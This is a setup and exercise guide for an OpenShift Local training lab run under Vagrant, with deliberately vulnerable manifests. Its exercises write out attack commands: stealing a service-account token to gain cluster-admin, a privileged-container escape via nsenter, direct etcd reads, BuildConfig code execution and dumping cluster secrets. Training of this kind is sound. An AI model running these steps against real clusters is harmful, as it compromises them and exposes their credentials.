# Post-Vagrant Setup

## Verify CRC is healthy

```bash
vagrant ssh
crc status
# CRC VM:          Running
# OpenShift:       Running (v4.14.x)
# Disk Usage:      X of 60 GB
# RAM Usage:       ~13 GB of 14 GB
```

```bash
oc get nodes
# NAME                 STATUS   ROLES                         AGE
# crc-xxx-master-0     Ready    control-plane,master,worker   Xm
```

## Get console credentials

```bash
vagrant ssh -c "crc console --credentials"
# To login as a regular user, run 'oc login -u developer -p developer https://api.crc.testing:6443'.
# To login as an admin, run 'oc login -u kubeadmin -p <generated-password> https://api.crc.testing:6443'.
```

## Apply lab manifests (if not auto-applied)

```bash
vagrant ssh
oc login -u kubeadmin -p <password> https://api.crc.testing:6443 --insecure-skip-tls-verify
kubectl apply -f /vagrant/configs/cluster/
kubectl apply -f /vagrant/configs/vulnerable/
kubectl apply -f /vagrant/configs/target/
```

## Check console proxy is working

The `socat` services forward `192.168.56.10 → 192.168.130.11` (CRC VM):

```bash
vagrant ssh
systemctl status crc-proxy-api crc-proxy-https crc-proxy-http

# Test from inside VM
curl -sk https://192.168.130.11:6443/version | jq .gitVersion
curl -sk https://192.168.56.10:6443/version | jq .gitVersion   # via proxy
```

If proxy is down after a reboot:
```bash
vagrant ssh
sudo systemctl restart crc-proxy-api crc-proxy-https crc-proxy-http
```

## CRC stopped after host reboot

CRC's inner VM does not auto-start:
```bash
vagrant ssh
crc start      # takes ~3-5 min on subsequent starts (no download)
```

---

## Troubleshooting

### Nested virtualization not available

```bash
vagrant ssh
grep -m1 'vmx\|svm' /proc/cpuinfo
```

If empty: go to VMware Workstation → VM Settings → Processors → enable
"Virtualize Intel VT-x/EPT or AMD-V/RVI", then `vagrant reload --provision`.

### CRC start fails — not enough RAM

```bash
vagrant ssh
crc config set memory 12288   # reduce to 12 GB if needed (minimum)
crc start
```

### Re-run CRC setup from scratch

```bash
vagrant ssh
crc delete -f
crc setup
crc start
```

---

## OpenShift web console — what to explore

### 1. Cluster overview
`Home → Overview` — node status, cluster operators, alerts.

### 2. SCCs (Security Context Constraints)
`Administration → Security Context Constraints`
Equivalent to Pod Security Admission in vanilla k8s, but much more granular.
`privileged` SCC = full node access if granted to a workload.

### 3. RBAC
`User Management → RoleBindings`
Find the `vuln-app-cluster-admin` binding — this is the escalation path.

### 4. Routes
`Networking → Routes`
OpenShift HAProxy ingress. Create a route to expose any internal service.

### 5. BuildConfigs (RCE vector)
`Builds → BuildConfigs`
The `vuln-build` config in `vuln-app` points at a git repo that executes during build.

### 6. Events and audit
`Home → Events` — real-time cluster events.
`Observe → Logs` — stream pod logs.

---

## OpenShift attack exercises

### Exercise 1 — RBAC escalation (SA token → cluster-admin)

```bash
# Start with zero credentials
oc login -u developer -p developer https://api.crc.testing:6443 --insecure-skip-tls-verify

# Get exec into a running pod in vuln-app
oc project vuln-app
oc get pods
oc exec -it <pod-name> -- sh

# Inside pod: grab the SA token
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)

# Use token from attacker position
oc --token=$TOKEN --server=https://api.crc.testing:6443 --insecure-skip-tls-verify auth can-i --list
# → should show cluster-admin permissions
```

### Exercise 2 — SCC abuse (privileged container)

```bash
# Check what SCC a pod is running under
oc get pod vuln-privileged-app-xxx -n vuln-app \
  -o jsonpath='{.metadata.annotations.openshift\.io/scc}'

# If privileged — container escape
oc exec -it vuln-privileged-app-xxx -n vuln-app -- sh
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
# Now root on the CRC node
```

### Exercise 3 — etcd direct access

```bash
# From inside the CRC node (after Exercise 2 escape)
ETCDCTL_API=3 etcdctl \
  --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/static-pod-resources/etcd-certs/configmaps/etcd-serving-ca/ca-bundle.crt \
  --cert=/etc/kubernetes/static-pod-resources/etcd-member/system:etcd-peer:crc-xxx.crt \
  --key=/etc/kubernetes/static-pod-resources/etcd-member/system:etcd-peer:crc-xxx.key \
  get /registry/secrets/ctf/flag | strings
```

### Exercise 4 — BuildConfig RCE

```bash
oc project vuln-app
# Trigger the vulnerable build
oc start-build vuln-build

# Watch build logs — the build pod executes code from the source repo
oc logs -f bc/vuln-build

# Secrets mounted in build pod
oc exec -it vuln-build-1-build -- env | grep -i 'password\|key\|secret'
```

### Exercise 5 — Secret exfiltration via RBAC

```bash
# As kubeadmin or after escalating
oc get secrets -A -o json | jq '.items[] | select(.type != "kubernetes.io/service-account-token") | {name:.metadata.name, ns:.metadata.namespace}'

# Decode a secret
oc get secret flag -n ctf -o jsonpath='{.data.flag}' | base64 -d
```
